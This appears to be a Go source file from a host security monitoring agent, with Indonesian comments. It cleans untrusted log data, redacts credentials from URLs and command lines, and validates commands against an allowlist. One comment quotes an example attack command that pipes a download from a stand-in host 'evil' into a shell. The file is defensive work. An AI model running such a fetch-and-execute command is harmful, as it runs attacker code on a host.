// Package collector mengumpulkan fakta dari host (log, file, /proc) dan
// menandai pola yang dikenal. Collector tidak mengirim apa pun; keputusan
// notifikasi ada di paket rules.
package collector

import (
	"context"
	"net/url"
	"regexp"
	"strings"
	"time"
	"unicode"
	"unicode/utf8"

	"github.com/andrastuff/sentinel-guard/internal/event"
)

// Observation adalah satu temuan collector dengan severity bawaan.
// Isi Title dan Attributes berasal dari data host yang tidak tepercaya dan
// sudah dibersihkan (Clean) serta dibatasi panjangnya.
type Observation struct {
	Type       string
	RuleID     string
	Severity   event.Severity
	Key        string // kunci dedup/cooldown
	Title      string
	Attributes map[string]any
}

// Collector dijalankan berkala oleh agen. state adalah cursor buram milik
// collector (string kosong pada putaran pertama); nilai baru dikembalikan dan
// disimpan atomik bersama hasilnya.
type Collector interface {
	Name() string
	Every() time.Duration
	Collect(ctx context.Context, state string, now time.Time) ([]Observation, string, error)
}

// FromStart diimplementasikan collector berbasis log untuk mode scan-once
// -from-start: membaca isi log yang ada sejak awal, bukan dari akhir.
type FromStart interface {
	FromStartState() string
}

const (
	maxTitle = 200
	maxAttr  = 300
)

// Clean membuang karakter kontrol, memperbaiki UTF-8 rusak, dan memotong panjang.
func Clean(s string, limit int) string {
	if !utf8.ValidString(s) {
		s = strings.ToValidUTF8(s, "�")
	}
	s = strings.Map(func(r rune) rune {
		if r == '\t' {
			return ' '
		}
		if unicode.IsControl(r) {
			return -1
		}
		return r
	}, s)
	if utf8.RuneCountInString(s) > limit {
		runes := []rune(s)
		s = string(runes[:limit]) + "…"
	}
	return s
}

var sensitiveParam = regexp.MustCompile(`(?i)^(token|access_token|key|api_key|apikey|secret|password|passwd|pwd|signature|sig|code|otp|auth|session|x-amz-[a-z-]+)$`)

// RedactPath menyamarkan nilai query yang tampak seperti kredensial.
func RedactPath(raw string) string {
	path, query, ok := strings.Cut(raw, "?")
	if !ok {
		return Clean(raw, maxAttr)
	}
	parts := strings.Split(query, "&")
	for i, p := range parts {
		k, _, hasValue := strings.Cut(p, "=")
		name, err := url.QueryUnescape(k)
		if err != nil {
			name = k
		}
		if hasValue && sensitiveParam.MatchString(name) {
			parts[i] = k + "=***"
		}
	}
	return Clean(path+"?"+strings.Join(parts, "&"), maxAttr)
}

var sensitiveArg = regexp.MustCompile(`(?i)((?:pass(?:word)?|passwd|pwd|token|secret|api[_-]?key|key|auth)[=:]\s*)\S+`)
var sensitiveFlag = regexp.MustCompile(`(?i)(-p\s*|--password[= ]\s*)\S+`)

// RedactCmd menyamarkan argumen yang tampak seperti kredensial pada cmdline.
func RedactCmd(cmd string) string {
	cmd = sensitiveArg.ReplaceAllString(cmd, "${1}***")
	cmd = sensitiveFlag.ReplaceAllString(cmd, "${1}***")
	return Clean(cmd, maxAttr)
}

func matchAny(res []*regexp.Regexp, s string) int {
	for i, re := range res {
		if re.MatchString(s) {
			return i
		}
	}
	return -1
}

// cmdChain memisahkan perintah shell yang dirangkai.
var cmdChain = regexp.MustCompile(`;|&&|\|\|?`)

// AllowedCmd: cmd cocok dengan daftar izin. Perintah yang merangkai beberapa
// perintah (; && || |) hanya diizinkan bila SETIAP bagiannya juga cocok, dan
// substitusi perintah (` atau $( ) tidak pernah diizinkan. Ini mencegah
// penyerang menyamarkan perintahnya di balik pola yang sah, mis.
// "sh -c php artisan x; curl evil | sh".
func AllowedCmd(allow []*regexp.Regexp, cmd string) bool {
	if matchAny(allow, cmd) < 0 {
		return false
	}
	if strings.ContainsAny(cmd, "`\n") || strings.Contains(cmd, "$(") {
		return false
	}
	parts := cmdChain.Split(cmd, -1)
	if len(parts) == 1 {
		return true
	}
	for _, p := range parts {
		p = strings.TrimSpace(strings.Trim(strings.TrimSpace(p), "()"))
		if p != "" && matchAny(allow, p) < 0 {
			return false
		}
	}
	return true
}
